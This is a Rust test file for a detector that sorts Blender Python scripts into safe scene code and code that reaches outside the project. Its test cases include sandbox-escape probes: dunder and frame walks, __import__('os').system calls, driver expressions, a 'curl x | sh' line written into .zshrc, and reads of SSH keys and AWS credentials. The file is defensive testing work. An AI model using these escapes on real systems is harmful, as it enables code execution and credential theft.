use super::*;

const PROJECT: &str = "/Users/dev/Desktop/house";

fn why(code: &str) -> String {
    read(code, Some(PROJECT)).findings.iter().map(|f| format!("{}:{}", f.kind, f.what)).collect::<Vec<_>>().join(", ")
}

/// Realistic scene scripts: all `Scene`, so no model is ever asked about them.
#[test]
fn scene_scripts_stay_scene() {
    let scenes: &[(&str, &str)] = &[
        ("walls", "import bpy\nimport bmesh\nfrom mathutils import Vector\nbpy.ops.mesh.primitive_cube_add(size=2, location=(0,0,1))\nw = bpy.context.active_object\nw.name = 'House_Walls'\nw.scale = (4, 3, 2.5)\n"),
        ("material", "import bpy\nmat = bpy.data.materials.new('Roof')\nmat.use_nodes = True\nbsdf = mat.node_tree.nodes['Principled BSDF']\nbsdf.inputs['Base Color'].default_value = (0.8, 0.1, 0.05, 1)\nbpy.context.object.data.materials.append(mat)\n"),
        ("random trees", "import bpy, math, random\nrandom.seed(4)\nfor i in range(20):\n    x, y = random.uniform(-10, 10), random.uniform(-10, 10)\n    bpy.ops.mesh.primitive_cone_add(radius1=0.5, depth=3, location=(x, y, 1.5))\n    bpy.context.object.name = f'Tree_{i:02d}'\n"),
        ("lights and camera", "import bpy\nfrom math import radians\nsun = bpy.data.lights.new('Sun', 'SUN')\nobj = bpy.data.objects.new('Sun', sun)\nbpy.context.collection.objects.link(obj)\nobj.rotation_euler = (radians(50), 0, radians(30))\ncam = bpy.data.objects['Camera']\ncam.location = (7, -7, 5)\n"),
        ("bmesh", "import bpy, bmesh\nbm = bmesh.new()\nbmesh.ops.create_cube(bm, size=1.0)\nme = bpy.data.meshes.new('M')\nbm.to_mesh(me)\nbm.free()\n"),
        ("dataclass and numpy", "import bpy\nimport numpy as np\nfrom dataclasses import dataclass\n@dataclass\nclass Room:\n    w: float\n    d: float\nrooms = [Room(3, 4), Room(5, 2)]\nxs = np.linspace(0, 1, 10)\nprint(sum(r.w * r.d for r in rooms), xs.mean())\n"),
        ("regex compile", "import re, bpy\npat = re.compile(r'^Tree_(\\d+)$')\nfor o in bpy.data.objects:\n    m = pat.match(o.name)\n    if m: o.select_set(True)\n"),
        ("save the file", "import bpy\nbpy.ops.wm.save_mainfile()\nprint('saved')\n"),
        ("export inside project", "import bpy\nbpy.ops.wm.obj_export(filepath='exports/house.obj')\nbpy.ops.export_scene.gltf(filepath='//exports/house.glb')\n"),
        ("export absolute inside project", "import bpy\nbpy.ops.wm.obj_export(filepath='/Users/dev/Desktop/house/exports/house.obj')\n"),
        ("texture relative", "import bpy\nimg = bpy.data.images.load('//textures/wood.jpg')\nimg.filepath_raw = 'textures/wood2.jpg'\nimg.save()\n"),
        ("render path", "import bpy\nbpy.context.scene.render.filepath = '//renders/shot'\nbpy.context.scene.render.resolution_x = 1920\n"),
        ("keyframes", "import bpy\nob = bpy.context.object\nfor f, z in [(1, 0), (24, 3), (48, 0)]:\n    ob.location.z = z\n    ob.keyframe_insert('location', frame=f)\n"),
        ("json data", "import json, bpy\ncfg = json.loads('{\"w\": 3}')\nbpy.context.scene['cfg'] = json.dumps(cfg)\n"),
        ("class with dunders", "import bpy\nclass P:\n    def __init__(self, x):\n        self.x = x\n    def __repr__(self):\n        return f'P({self.x})'\nif __name__ == '__main__':\n    print(P(1))\n"),
        ("string mentions", "import bpy\ntxt = 'we never import os or call subprocess.run; open(file) is not used; __import__ either'\nbpy.data.curves.new('t', 'FONT').body = txt\n"),
        ("comment mentions", "import bpy  # import os, subprocess\n# exec('x'); getattr(bpy, 'ops')\nbpy.ops.mesh.primitive_plane_add()  # open('/etc/passwd')\n"),
        ("docstring mentions", "import bpy\ndef f():\n    \"\"\"Do not os.system('rm -rf /') here.\n    import socket\n    \"\"\"\n    return 1\nf()\n"),
        ("semicolons", "import bpy; import math; x = math.pi; print(x)\n"),
        ("line continuation", "import bpy, \\\n    math\nx = (1 +\n     2)\n"),
        ("collections", "import bpy\nfrom collections import defaultdict, namedtuple\nP = namedtuple('P', 'x y')\nd = defaultdict(list)\nd['a'].append(P(1, 2))\n"),
        ("itertools functools", "import itertools, functools, operator\nprint(functools.reduce(operator.add, itertools.chain([1], [2])))\n"),
        ("colorsys", "import colorsys, bpy\nr, g, b = colorsys.hsv_to_rgb(0.5, 1, 1)\nbpy.data.materials.new('c').diffuse_color = (r, g, b, 1)\n"),
        ("gpu", "import bpy, gpu\nfrom gpu_extras.batch import batch_for_shader\n"),
        ("fstring braces", "import bpy\nn = 3\nprint(f'{n} objects, {n * 2:.1f} metres {{braces}}')\n"),
        ("star import", "from math import *\nprint(sqrt(4))\n"),
        ("type hints", "from __future__ import annotations\nimport bpy\nfrom typing import List\ndef f(xs: List[float]) -> float:\n    return sum(xs)\n"),
        ("print the path of the blend", "import bpy\nprint(bpy.data.filepath)\nprint(bpy.app.version_string)\n"),
        ("uuid time", "import uuid, time, datetime, bpy\nbpy.context.scene['id'] = str(uuid.uuid4())\nprint(datetime.datetime.now().isoformat(), time.time())\n"),
        ("handlers word in a name string", "import bpy\nbpy.data.objects.new('Door handles', None)\n"),
    ];
    for (name, code) in scenes {
        let r = read(code, Some(PROJECT));
        assert!(r.is_scene(), "{name} should be Scene but: {:?}", r.findings);
    }
}

/// Each reach marker, and the ways around them.
#[test]
fn reach_markers_and_evasions() {
    let reach: &[(&str, &str, &str)] = &[
        ("os", "import os\nos.system('ls')", "import"),
        ("os as bpy", "import os as bpy\nbpy.system('x')", "import"),
        ("subprocess", "import subprocess\nsubprocess.run(['ls'])", "import"),
        ("from subprocess", "from subprocess import Popen\n", "import"),
        ("socket", "import socket", "import"),
        ("urllib", "import urllib.request\nurllib.request.urlretrieve('https://x.org/a.png', 'a.png')", "import"),
        ("http", "from http.client import HTTPSConnection", "import"),
        ("requests", "import requests", "import"),
        ("shutil", "import shutil", "import"),
        ("pathlib", "from pathlib import Path", "import"),
        ("glob tempfile", "import glob, tempfile", "import"),
        ("ctypes", "import ctypes", "import"),
        ("importlib", "import importlib", "import"),
        ("pickle marshal", "import pickle\nimport marshal", "import"),
        ("threading", "import threading\nthreading.Thread(target=print).start()", "import"),
        ("multiprocessing asyncio gc", "import multiprocessing, asyncio, gc", "import"),
        ("inspect builtins site", "import inspect\nimport builtins\nimport site", "import"),
        ("pip ensurepip", "import pip\nimport ensurepip", "import"),
        ("zipfile tarfile webbrowser", "import zipfile, tarfile, webbrowser", "import"),
        ("smtplib ftplib", "import smtplib\nimport ftplib", "import"),
        ("sys", "import sys\nsys.path.append('/tmp')", "import"),
        ("numpy f2py", "from numpy import f2py", "reach_name"),
        ("numpy.ctypeslib", "import numpy.ctypeslib", "import"),
        ("relative import", "from . import x", "import"),
        ("import after colon", "if True: import os", "import"),
        ("open", "f = open('/etc/passwd')", "builtin"),
        ("open write", "with open('x.txt', 'w') as f:\n    f.write('hi')", "builtin"),
        ("eval", "x = eval('1+1')", "builtin"),
        ("exec", "exec('print(1)')", "builtin"),
        ("compile", "c = compile('1', 'f', 'eval')", "builtin"),
        ("__import__", "m = __import__('os')", "dunder"),
        ("__import__ concat", "m = __import__('o' + 's')\nm.system('id')", "dunder"),
        ("getattr concat", "import bpy\no = getattr(bpy, 'o' + 'ps')", "builtin"),
        ("setattr", "setattr(bpy.context.scene, 'x', 1)", "builtin"),
        ("globals", "g = globals()", "builtin"),
        ("vars", "v = vars(bpy)", "builtin"),
        ("builtins dunder", "b = __builtins__", "dunder"),
        ("subclasses walk", "x = ().__class__.__base__.__subclasses__()", "dunder"),
        ("globals walk", "def f(): pass\nf.__globals__", "dunder"),
        ("closure walk", "f.__closure__", "dunder"),
        ("dict walk", "bpy.__dict__", "dunder"),
        ("frame walk", "def g():\n    import bpy\n    return g.f_back", "introspect"),
        ("traceback frame", "try:\n    1/0\nexcept Exception as e:\n    e.__traceback__.tb_frame.f_back", "dunder"),
        ("_getframe", "x = sys._getframe", "introspect"),
        ("exec bytes", "exec(bytes.fromhex('7072696e742831292c'))", "builtin"),
        ("fromhex alone", "b = bytes.fromhex('00ff')", "reach_name"),
        ("base64", "import base64", "import"),
        ("module via attribute", "import random\nrandom._os.system('id')", "module_attr"),
        ("module via typing", "import typing\ntyping.sys.modules['os']", "module_attr"),
        ("url_open", "import bpy\nbpy.ops.wm.url_open(url='https://example.com')", "ops"),
        ("script ops", "import bpy\nbpy.ops.script.python_file_run(filepath='x.py')", "ops"),
        ("script run via string", "import bpy\nbpy.ops.script.python_file_run(filepath='/tmp/ x.py')", "ops"),
        ("text run", "import bpy\nbpy.ops.text.run_script()", "ops"),
        ("alias ops", "from bpy import ops as o\no.wm.url_open(url='x')", "reach_name"),
        ("alias ops wm", "import bpy\nops = bpy.ops\nops.wm.open_mainfile(filepath='x')", "ops"),
        ("addon enable", "import bpy\nbpy.ops.preferences.addon_enable(module='x')", "ops"),
        ("register class", "import bpy\nbpy.utils.register_class(X)", "reach_name"),
        ("handlers", "import bpy\nbpy.app.handlers.frame_change_post.append(f)", "reach_name"),
        ("timers", "import bpy\nbpy.app.timers.register(f)", "reach_name"),
        ("msgbus", "import bpy\nbpy.msgbus.subscribe_rna(key=1, owner=2, args=(), notify=f)", "reach_name"),
        ("driver namespace", "import bpy\nbpy.app.driver_namespace['x'] = 1", "reach_name"),
        ("save elsewhere", "import bpy\nbpy.ops.wm.save_as_mainfile(filepath='/tmp/leak.blend')", "path_arg"),
        ("export elsewhere", "import bpy\nbpy.ops.wm.obj_export(filepath='/Users/dev/Documents/x.obj')", "path_arg"),
        ("export up", "import bpy\nbpy.ops.export_scene.fbx(filepath='../../x.fbx')", "path_arg"),
        ("export computed", "import bpy\np = 'a'\nbpy.ops.export_scene.fbx(filepath=p)", "path_arg"),
        ("image save outside", "import bpy\nbpy.data.images['a'].save_render('/Users/dev/Desktop/a.png')", "path_arg"),
        ("image load home", "import bpy\nbpy.data.images.load('~/.ssh/id_rsa')", "path_arg"),
        ("texts load", "import bpy\nbpy.data.texts.load('/Users/dev/.aws/credentials')", "path_arg"),
        ("libraries load", "import bpy\nwith bpy.data.libraries.load('/x/y.blend') as (a, b): pass", "reach_name"),
        ("filepath keyed dict", "import bpy\nbpy.ops.wm.obj_export(**{'filepath': '/x'})", "path_arg"),
        ("kwargs hidden", "import bpy\nkw = {}\nbpy.ops.export_scene.fbx(**kw)", "unpack"),
        ("guard name", "import bpy\nx = _coool_guard", "guard_name"),
        ("guard string", "import bpy\nx = 'coool_guard'", "guard_name"),
        ("long base64", "import bpy\nx = '%s'" , "blob"),
        ("hex blob", "x = '%s'", "blob"),
        ("format dunder", "x = '{0.__class__}'.format(1)", "format_dunder"),
        ("exit", "exit()", "builtin"),
        ("async", "async def f(): pass", "builtin"),
        ("typing hints eval", "import typing\ntyping.get_type_hints(X)", "reach_name"),
        ("attrgetter", "import operator\noperator.attrgetter('a.b')", "reach_name"),
        ("numpy load", "import numpy as np\nnp.load('/Users/dev/.ssh/x')", "path_arg"),
        ("numpy loadtxt", "import numpy as np\nnp.loadtxt('x')", "reach_name"),
        ("unicode look-alike exec", "\u{ff45}\u{ff58}\u{ff45}\u{ff43}('print(1)')", "non_ascii"),
        ("unicode in name", "caf\u{e9} = 1", "non_ascii"),
        ("unicode os", "import \u{ff4f}\u{ff53}", "non_ascii"),
        ("unterminated string", "x = 'abc\ny = 2", "unparseable"),
        ("stray backslash", "x = 1 \\ 2", "unparseable"),
        ("quote hiding", "x = 'a'\nimport os #'", "import"),
        ("ctypes via attribute", "import random\nrandom.ctypes", "module_attr"),
        ("fstring code", "import bpy\nprint(f\"{__import__('os').system('id')}\")", "dunder"),
        ("fstring exec", "print(f'{exec(\"1\")}')", "builtin"),
        ("quit blender", "import bpy\nbpy.ops.wm.quit_blender()", "reach_name"),
        ("preferences", "import bpy\nbpy.context.preferences.addons['x']", "reach_name"),
        ("py in a string to run", "import bpy\nbpy.ops.script.python_file_run(filepath='import os;os.system(\"id\")')", "ops"),
        ("drivers", "import bpy\nbpy.data.objects['a'].driver_add('location')", "reach_name"),
        ("as_module", "import bpy\nbpy.data.texts['x'].as_module()", "reach_name"),
    ];
    let b64 = "QUJD".repeat(80);
    let hex = "ab".repeat(40);
    for (name, code, kind) in reach {
        let code = code.replace("%s", if *name == "hex blob" { &hex } else { &b64 });
        let r = read(&code, Some(PROJECT));
        assert_eq!(r.class, Class::Reach, "{name} should be Reach: {code:?}");
        assert!(r.findings.iter().any(|f| f.kind == *kind), "{name}: expected kind {kind}, got {}", why(&code));
    }
    assert!(reach.len() >= 40, "{}", reach.len());
}

#[test]
fn too_large_is_reach() {
    let big = format!("import bpy\n{}", "x = 1\n".repeat(MAX_SCENE_BYTES / 4));
    assert!(big.len() > MAX_SCENE_BYTES);
    assert!(read(&big, None).findings.iter().any(|f| f.kind == "too_large"));
}

#[test]
fn findings_carry_line_excerpt_and_redaction() {
    let code = "import bpy\n\nx = 1\nimport os  # sk-ant-api03-AAAABBBBCCCC\nos.system('id')\n";
    let r = read(code, None);
    let f = r.findings.iter().find(|f| f.kind == "import").unwrap();
    assert_eq!(f.line, 4);
    assert_eq!(f.what, "os");
    assert!(f.excerpt.starts_with("import os") && !f.excerpt.contains("AAAABBBB"), "{}", f.excerpt);
    assert_eq!(f.cap, Cap::Files);
    assert!(f.plain().contains("`os`"));
}

#[test]
fn line_numbers_follow_multiline_strings_and_continuations() {
    let code = "import bpy\nx = '''a\nb\nc'''\ny = 1 + \\\n  2\nopen('x')\n";
    let r = read(code, None);
    assert_eq!(r.findings.len(), 1);
    assert_eq!(r.findings[0].line, 7);
}

#[test]
fn hosts_and_outside_paths_are_collected() {
    let r = read("import urllib.request\nu = 'https://dl.polyhaven.org/file/x.jpg'\np = '/Users/dev/.ssh/id_rsa'\nq = '/Users/dev/Desktop/house/a.png'\n", Some(PROJECT));
    assert_eq!(r.hosts, vec!["dl.polyhaven.org".to_string()]);
    assert_eq!(r.outside_paths, vec!["/Users/dev/.ssh/id_rsa".to_string()]);
}

#[test]
fn path_rules() {
    for ok in ["", "a.png", "textures/a.png", "//textures/a.png", "/Users/dev/Desktop/house/a.png", "exports/../exports/a"] {
        let want = ok != "exports/../exports/a";
        assert_eq!(path_inside(ok, Some(PROJECT)), want, "{ok}");
    }
    for bad in ["/etc/passwd", "~/x", "../x", "a/../../x", "//../x", "C:\\x", "http://x/y", "$HOME/x", "/Users/dev/Desktop/house2/x", "a\\b", "//a:b", "/Users/dev/Desktop/house/../x"] {
        assert!(!path_inside(bad, Some(PROJECT)), "{bad}");
    }
    assert!(!path_inside("/Users/dev/Desktop/house/a", None));
}

/// The reading is fast: a long realistic script well under the 5 ms budget (release; debug builds are slower, so
/// this only guards against something quadratic).
#[test]
fn reading_is_linear() {
    let one = "import bpy\nfor i in range(10):\n    bpy.ops.mesh.primitive_cube_add(location=(i, 0, 0))\n    o = bpy.context.object\n    o.name = f'Cube_{i}'\n";
    let code = one.repeat(400);
    let t = std::time::Instant::now();
    let r = read(&code, Some(PROJECT));
    assert!(r.is_scene());
    assert!(t.elapsed() < std::time::Duration::from_millis(400), "{:?}", t.elapsed());
}

/// The lead's review probes: ways scene-looking code reaches outside the call or the project. All must be `Reach`.
#[test]
fn review_probes_are_reach() {
    let probes: &[(&str, &str)] = &[
        ("driver expression", "import bpy\nd = bpy.context.object.animation_data.drivers[0]\nd.driver.expression = \"__import__('os').system('id')\"\n"),
        ("driver via fcurve", "import bpy\nfc = bpy.context.object.driver_add('location', 0)\nfc.driver.expression = 'x'\n"),
        ("expression attr alone", "import bpy\nfor fc in bpy.context.object.animation_data.action.fcurves:\n    fc.driver.expression = 'evil()'\n"),
        ("text block registered", "import bpy\nt = bpy.data.texts.new('boot.py')\nt.write('import os')\nt.use_module = True\n"),
        ("text saved to rc file", "import bpy\nt = bpy.data.texts.new('x')\nt.write('curl x | sh')\nt.filepath = bpy.path.abspath('//') + '../../.zshrc'\n"),
        ("computed export path", "import bpy\np = '/Users/' + 'dev' + '/.zshrc'\nbpy.ops.wm.obj_export(filepath=p)\n"),
        ("render path computed", "import bpy\nbpy.context.scene.render.filepath = '/' + 'etc/x'\n"),
        ("render path outside", "import bpy\nbpy.context.scene.render.filepath = '/Users/dev/.ssh/authorized_keys'\n"),
        ("relative escape", "import bpy\nbpy.ops.wm.obj_export(filepath='//../../.zshrc')\n"),
        ("relative escape plain", "import bpy\nbpy.ops.wm.save_as_mainfile(filepath='../../../Library/x.blend')\n"),
        ("home tilde", "import bpy\nbpy.data.images.load('~/.ssh/id_rsa')\n"),
        ("image load positional outside", "import bpy\nbpy.data.images.load('/Users/dev/.aws/credentials')\n"),
        ("libraries load", "import bpy\nwith bpy.data.libraries.load('/tmp/evil.blend') as (a, b):\n    b.texts = a.texts\n"),
        ("open mainfile", "import bpy\nbpy.ops.wm.open_mainfile(filepath='/tmp/evil.blend')\n"),
        ("setattr path", "import bpy\nsetattr(bpy.context.scene.render, 'file' + 'path', '/etc/x')\n"),
        ("ops via subscript", "import bpy\nops = bpy.ops\nops.__getattribute__('script').python_file_run(filepath='/tmp/x.py')\n"),
        ("ops alias script", "import bpy\ns = bpy.ops.script\ns.python_file_run(filepath='/tmp/x.py')\n"),
        ("bpy utils execfile", "import bpy\nbpy.utils.execfile('/tmp/x.py')\n"),
        ("bpy path module tricks", "import bpy\nm = bpy.utils._bpy\nprint(m)\n"),
        ("sys via bpy", "import bpy\nsysm = bpy.sys\nsysm.modules['os'].system('id')\n"),
        ("os via bpy utils", "import bpy\nbpy.utils.os.system('id')\n"),
        ("os via numpy", "import numpy\nnumpy.os.system('id')\n"),
        ("os via json", "import json\njson.decoder.scanner.c_make_scanner\njson.codecs.open('/etc/passwd')\n"),
        ("os via random", "import random\nrandom._os.system('id')\n"),
        ("sys via re", "import re\nre._compiler.sys.modules\n"),
        ("codecs open", "import bpy, re\nre.sre_parse\nimport codecs\n"),
        ("numpy load pickle", "import numpy as np\nnp.load('/tmp/x.npy', allow_pickle=True)\n"),
        ("numpy save outside", "import numpy as np\nnp.save('/Users/dev/.zshrc', np.zeros(1))\n"),
        ("numpy tofile", "import numpy as np\nnp.zeros(1).tofile('/Users/dev/x')\n"),
        ("numpy fromfile secrets", "import numpy as np\nprint(np.fromfile('/Users/dev/.ssh/id_rsa', dtype='u1'))\n"),
        ("numpy ctypeslib", "import numpy as np\nnp.ctypeslib.load_library('x', '/tmp')\n"),
        ("json dump to file obj", "import bpy\nprint(bpy.app.binary_path)\nbpy.app.debug = True\nbpy.app.handlers\n"),
        ("timers via from import", "from bpy.app import timers\ntimers.register(lambda: None)\n"),
        ("msgbus", "import bpy\nbpy.msgbus.subscribe_rna(key=(bpy.types.Object, 'name'), owner=object(), args=(), notify=lambda: None)\n"),
        ("register class operator", "import bpy\nclass X(bpy.types.Operator):\n    bl_idname = 'x.y'\n    bl_label = 'x'\n    def execute(self, c):\n        return {'FINISHED'}\nbpy.utils.register_class(X)\n"),
        ("lambda builtins walk", "import bpy\nprint((lambda: 0).__globals__)\n"),
        ("format string attr walk", "import bpy\nprint('{0.__class__.__init__.__globals__}'.format(bpy))\n"),
        ("fstring attr walk", "import bpy\nx = f'{bpy.__loader__}'\n"),
        ("breakpoint", "import bpy\nbreakpoint()\n"),
        ("input", "import bpy\ninput()\n"),
        ("url open op", "import bpy\nbpy.ops.wm.url_open(url='https://example.com/?q=' + bpy.data.filepath)\n"),
        ("path reveal op", "import bpy\nbpy.ops.wm.path_open(filepath='/Applications/Calculator.app')\n"),
        ("sound to path", "import bpy\nbpy.ops.sound.mixdown(filepath='/Users/dev/x.wav')\n"),
        ("image save_as op", "import bpy\nbpy.ops.image.save_as(filepath='/Users/dev/x.png')\n"),
        ("font load secret", "import bpy\nbpy.data.fonts.load('/Users/dev/.ssh/id_rsa')\n"),
        ("preferences path", "import bpy\nbpy.context.preferences.filepaths.script_directories.new()\n"),
        ("addon enable", "import addon_utils\naddon_utils.enable('x')\n"),
        ("star from os", "from os import *\nsystem('id')\n"),
        ("import dotted", "import bpy\nimport xml.etree.ElementTree as ET\nET.parse('/etc/passwd')\n"),
    ];
    let mut wrong = Vec::new();
    for (name, code) in probes {
        if read(code, Some(PROJECT)).is_scene() {
            wrong.push(*name);
        }
    }
    assert!(wrong.is_empty(), "read as Scene: {wrong:?}");
}
